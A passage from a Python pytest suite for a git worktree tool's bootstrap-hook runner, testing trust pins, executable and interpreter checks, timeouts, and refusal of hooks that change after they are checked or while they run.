        assert f'File "{EXEC_LABEL}"' in note and "tldrack-bootstrap-" not in note

    def test_a_timeout_names_the_hook_and_the_copy_is_still_removed(self, monkeypatch, lay):
        from worktree import create as create_mod

        bounded = create_mod.run_bounded
        copies = []

        def observe(command, timeout, **options):
            copies.append(Path(command[0]))
            return bounded(command, timeout, **options)

        monkeypatch.setattr(create_mod, "run_bounded", observe)
        monkeypatch.setattr(create_mod, "BOOTSTRAP_TIMEOUT_SECONDS", 1)
        assert self.run(lay, "#!/bin/sh\nexec sleep 30\n") == f"`{EXEC_LABEL}` timed out after 1s"
        assert len(copies) == 1 and not copies[0].exists()

    def test_a_missing_interpreter_is_named(self, lay):
        note = self.run(lay, "#!/nonexistent/interpreter -x\ntrue\n")
        assert note == f"could not run {EXEC_LABEL}: its interpreter `/nonexistent/interpreter -x` was not found"

    def test_a_missing_interpreter_behind_env_is_envs_own_failure(self, lay):
        note = self.run(lay, "#!/usr/bin/env tldrack-no-such-interpreter\ntrue\n")
        assert "tldrack-no-such-interpreter" in note and "tldrack-bootstrap-" not in note

    @pytest.mark.parametrize("body", [b"touch ran\n", b"\x7fELF\x02\x01\x01 not really a program"], ids=["text", "binary"])
    def test_a_file_that_is_no_program_says_so_and_never_falls_back_to_a_shell(self, lay, body):
        assert self.run(lay, body) == f"could not run {EXEC_LABEL}: it is not a program; begin it with a `#!` line"
        assert not (lay.bridge_cwd / "ran").exists()

    def test_a_refused_exec_in_a_noexec_temp_directory_is_a_note(self, monkeypatch, lay):
        from worktree import create as create_mod

        def refuse(argv, *_a, **_k):
            return -1, "", f"could not run {argv[0]} (PermissionError: [Errno 13] Permission denied: '{argv[0]}')"

        monkeypatch.setattr(create_mod, "run_bounded", refuse)
        note = self.run(lay, "#!/bin/sh\ntrue\n")
        assert note.startswith(f"could not run {EXEC_LABEL}: executing its private copy in ") and "noexec" in note

    def test_an_unknown_refusal_keeps_the_os_words_with_the_hook_named(self, monkeypatch, lay):
        from worktree import create as create_mod

        def refuse(argv, *_a, **_k):
            return -1, "", f"could not run {argv[0]} (OSError: [Errno 7] Argument list too long: '{argv[0]}')"

        monkeypatch.setattr(create_mod, "run_bounded", refuse)
        note = self.run(lay, "#!/bin/sh\ntrue\n")
        assert note == f"could not run {EXEC_LABEL}: OSError: [Errno 7] Argument list too long: '{EXEC_LABEL}'"

    def test_it_runs_exactly_the_bytes_it_is_given_with_direct_argv(self, monkeypatch, lay):
        from worktree import create as create_mod

        seen = []

        def look(argv, timeout, **kwargs):
            seen.append((argv, Path(argv[0]).read_bytes(), Path(argv[0]).stat().st_mode & 0o777, timeout, kwargs))
            return 0, "", ""

        monkeypatch.setattr(create_mod, "run_bounded", look)
        assert self.run(lay, b"#!/bin/sh\nexit 0\n", env={"A": "b"}) is None
        ((argv, data, mode, timeout, kwargs),) = seen
        assert argv[1:] == [str(lay.worktree), str(lay.main)] and data == b"#!/bin/sh\nexit 0\n" and mode == 0o700
        assert timeout == create_mod.BOOTSTRAP_TIMEOUT_SECONDS and kwargs == {"env": {"A": "b"}}
        assert not Path(argv[0]).exists()


class TestExecutableHookRoute:
    """`.tldrack/bootstrap` through discovery, its mode-bound pin and
    `run_bootstrap`: what the rack, `wt` and Claude Code's hook all call."""

    @pytest.fixture
    def lay(self, monkeypatch, tmp_path) -> BootstrapLayout:
        return bootstrap_layout(monkeypatch, tmp_path)

    def run(self, lay: BootstrapLayout, env: dict[str, str] | None = None) -> str | None:
        from worktree import create as create_mod
        from worktree.repo import read_repo_hooks

        return create_mod.run_bootstrap(read_repo_hooks(lay.main).bootstrap, lay.worktree, lay.main, env=env)

    def exec_pin(self, body: str | bytes) -> str:
        data = body.encode() if isinstance(body, str) else body
        return "exec:" + hook_trust.digest_of(data)

    @pytest.mark.parametrize("recorder", RECORDERS)
    def test_a_pinned_executable_runs_with_the_bash_routes_record(self, lay, recorder):
        lay.write_hook(bootstrap_recorder(lay.record))
        assert self.run(lay, env={"PROFILE_MARK": "p"}) is None
        legacy = read_record(lay.record)
        lay.script.unlink()
        lay.record.unlink()

        lay.write_exec_hook(recorder(lay.record))
        assert self.run(lay, env={"PROFILE_MARK": "p"}) is None
        record = read_record(lay.record)
        copy = Path(record.pop("self"))
        assert copy.suffix == "" and not copy.exists()
        legacy.pop("self")
        assert record == legacy

    def test_with_both_files_the_legacy_hook_is_selected(self, lay):
        from worktree.repo import read_repo_hooks

        lay.write_exec_hook(f"#!/bin/sh\ntouch {shlex.quote(str(lay.worktree / 'exec ran'))}\n")
        lay.write_hook(bootstrap_recorder(lay.record))  # its pin replaces the executable's
        hooks = read_repo_hooks(lay.main)
        assert hooks.bootstrap == lay.script and hooks.bootstrap_ignored == lay.exec_script
        assert self.run(lay) is None
        assert read_record(lay.record) is not None and not (lay.worktree / "exec ran").exists()

    def test_without_the_execute_bit_it_does_not_run_and_says_so(self, lay):
        body = bash_shebang_recorder(lay.record)
        lay.write_exec_hook(body, mode=0o644)
        assert self.run(lay) == "bootstrap hook not run: .tldrack/bootstrap is not executable (chmod +x it)"
        assert read_record(lay.record) is None
        lay.exec_script.chmod(0o700)  # the bit, not the bytes: the pin still holds
        assert self.run(lay) is None and read_record(lay.record) is not None

    def test_unpinned_it_names_the_exec_pin(self, lay):
        body = bash_shebang_recorder(lay.record)
        lay.write_exec_hook(body, pin=False)
        assert self.run(lay) == (
            f"bootstrap hook not run: .tldrack/bootstrap is not trusted yet. Read it, then: wt trust {self.exec_pin(body)}"
        )
        assert read_record(lay.record) is None

    def test_changed_bytes_stop_it_until_pinned_again(self, lay):
        original = bash_shebang_recorder(lay.record)
        lay.write_exec_hook(original)
        changed = original.replace("exit 0", "exit 0 # touched")
        lay.write_exec_hook(changed, pin=False)
        assert self.run(lay) == (
            "bootstrap hook not run: .tldrack/bootstrap is changed since it was trusted. "
            f"Read it, then: wt trust {self.exec_pin(changed)}"
        )
        assert read_record(lay.record) is None
        lay.write_exec_hook(changed)
        assert self.run(lay) is None and read_record(lay.record) is not None

    def test_the_same_bytes_renamed_across_modes_are_not_trusted(self, lay):
        body = bash_shebang_recorder(lay.record)
        digest = hook_trust.digest_of(body.encode())
        lay.write_hook(body)  # pinned as Bash, under the legacy name
        lay.script.rename(lay.exec_script)
        lay.exec_script.chmod(0o755)
        assert self.run(lay) == (
            "bootstrap hook not run: .tldrack/bootstrap is trusted only to run with /bin/bash. "
            f"Read it, then: wt trust exec:{digest}"
        )
        refused = hook_trust.pin(lay.main, lay.exec_script, digest)
        assert refused is not None and f"exec:{digest}" in refused and "no bootstrap hook" not in refused
        assert read_record(lay.record) is None

        assert hook_trust.pin(lay.main, lay.exec_script, f"exec:{digest}") is None
        assert self.run(lay) is None and read_record(lay.record) is not None
        lay.record.unlink()

        lay.exec_script.rename(lay.script)  # and back: the executable pin is not a Bash one
        assert self.run(lay) == (
            "bootstrap hook not run: .tldrack/bootstrap.sh is trusted only to run as its own program, by its #! line. "
            f"Read it, then: wt trust {digest}"
        )
        assert hook_trust.pin(lay.main, lay.script, f"exec:{digest}") is not None
        assert read_record(lay.record) is None

    def test_a_write_after_the_check_changes_nothing_that_runs(self, monkeypatch, lay):
        from worktree import create as create_mod

        lay.write_exec_hook(bash_shebang_recorder(lay.record))
        real = create_mod.run_bounded

        def swap_then_run(argv, *a, **k):
            lay.exec_script.write_text("#!/bin/sh\ntouch swapped\n")
            return real(argv, *a, **k)

        monkeypatch.setattr(create_mod, "run_bounded", swap_then_run)
        assert self.run(lay) is None and read_record(lay.record)["argc"] == "2"
        assert not (lay.bridge_cwd / "swapped").exists()

    def test_a_hook_that_rewrites_itself_mid_run_finishes_and_is_refused_next(self, lay):
        rewrite = 'printf "#!/bin/sh\\ntouch \\"%s/should-not-exist\\"\\n" "$1" > "$2/.tldrack/bootstrap"\n'
        lay.write_exec_hook(bash_shebang_recorder(lay.record, tail=rewrite))
        assert self.run(lay) is None and read_record(lay.record)["argc"] == "2"
        assert "changed since it was trusted" in self.run(lay)
        assert not (lay.worktree / "should-not-exist").exists()

    def test_os_refusals_name_the_hook(self, lay):
        lay.write_exec_hook("#!/nonexistent/interpreter\ntrue\n")
        assert self.run(lay) == "could not run .tldrack/bootstrap: its interpreter `/nonexistent/interpreter` was not found"
        lay.write_exec_hook("touch ran\n")
        assert self.run(lay) == "could not run .tldrack/bootstrap: it is not a program; begin it with a `#!` line"
        assert not (lay.bridge_cwd / "ran").exists()

    def test_status_names_the_selected_hook_and_its_pin(self, lay):
        body = "#!/bin/sh\ntrue\n"
        lay.write_exec_hook(body, pin=False, mode=0o644)
        digest = hook_trust.digest_of(body.encode())
        want = {"sha256": digest, "trusted": False, "hook": ".tldrack/bootstrap", "mode": "exec", "pin": f"exec:{digest}"}
        assert hook_trust.status(lay.main, lay.exec_script) == {**want, "executable": False}
        lay.write_exec_hook(body)
        assert hook_trust.status(lay.main, lay.exec_script) == {**want, "trusted": True, "executable": True}


class TestPinFile:
    """Legacy pins read as they stand; an executable pin is `exec:<digest>`."""

    def test_a_legacy_pin_file_is_read_without_migration(self, monkeypatch, tmp_path):
        import json

        lay = bootstrap_layout(monkeypatch, tmp_path)
        body = bootstrap_recorder(lay.record)
        lay.write_hook(body, pin=False)
        digest = hook_trust.digest_of(body.encode())
        key = str(lay.main.resolve())
        hook_trust.trust_path().parent.mkdir(parents=True, exist_ok=True)
        before = json.dumps({"version": 1, "pins": {key: digest, "/elsewhere": "not a pin", "/other": "exec:" + "a" * 64}})
        hook_trust.trust_path().write_text(before)
        from worktree import create as create_mod

        assert create_mod.run_bootstrap(lay.script, lay.worktree, lay.main) is None
        assert read_record(lay.record) is not None
        assert hook_trust.pins() == {key: digest, "/other": "exec:" + "a" * 64}
        assert hook_trust.trust_path().read_text() == before  # reading never rewrites it

    def test_pin_round_trip(self):
        digest = "b" * 64
        assert hook_trust.pin_of("bash", digest) == digest and hook_trust.parse_pin(digest) == ("bash", digest)
        assert hook_trust.pin_of("exec", digest) == f"exec:{digest}"
        assert hook_trust.parse_pin(f"exec:{digest}") == ("exec", digest)
        for bad in (None, 3, "", "exec:", "exec:" + "B" * 64, "bash:" + digest, "exec:exec:" + digest):
            assert hook_trust.parse_pin(bad) is None

    def test_a_read_error_reads_as_none(self, monkeypatch, tmp_path):
        script = tmp_path / "bootstrap"
        script.write_text("#!/bin/sh\n")

        class Broken:
            def __init__(self, *_a, **_k):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *_a):
                return False

            def read(self, _n):
                raise OSError(5, "Input/output error")

        monkeypatch.setattr(hook_trust.os, "fdopen", Broken)
        assert hook_trust.read_hook_file(script) is None

    def test_a_hook_that_grows_past_the_limit_after_its_stat_reads_as_none(self, monkeypatch, tmp_path):
        script = tmp_path / "bootstrap"
        script.write_bytes(b"#" * (hook_trust.HOOK_MAX_BYTES + 1))
        real = os.fstat
        monkeypatch.setattr(hook_trust.os, "fstat", lambda fd: os.stat_result((*real(fd)[:6], 10, *real(fd)[7:])))
        assert hook_trust.read_hook_file(script) is None

    def test_a_fifo_in_the_hooks_place_reads_as_none_without_hanging(self, tmp_path):
        fifo = tmp_path / "bootstrap"
        os.mkfifo(fifo)
        assert hook_trust.read_hook_file(fifo) is None


class TestAddWorktreeSparse:
    def calls(self, monkeypatch, sparse):
        from worktree import create as create_mod

        seen = []
        monkeypatch.setattr(create_mod, "run_bounded", lambda argv, *_a, **_k: seen.append(argv) or (0, "", ""))
        assert create_mod.add_worktree(Path("/repo"), Path("/tmp/none/wt"), "feat", "main", sparse_exclude=sparse) is None
        return seen

    def test_no_excludes_means_no_sparse_step(self, monkeypatch, tmp_path):
        monkeypatch.setattr(Path, "mkdir", lambda *_a, **_k: None)
        assert not any("sparse-checkout" in argv for argv in self.calls(monkeypatch, ()))

    def test_excludes_are_written_before_the_checkout(self, monkeypatch):
        monkeypatch.setattr(Path, "mkdir", lambda *_a, **_k: None)
        seen = self.calls(monkeypatch, ("assets/big",))
        steps = [argv[3] for argv in seen]
        assert steps == ["worktree", "sparse-checkout", "checkout"]
        assert seen[1][-1] == "!/assets/big/"
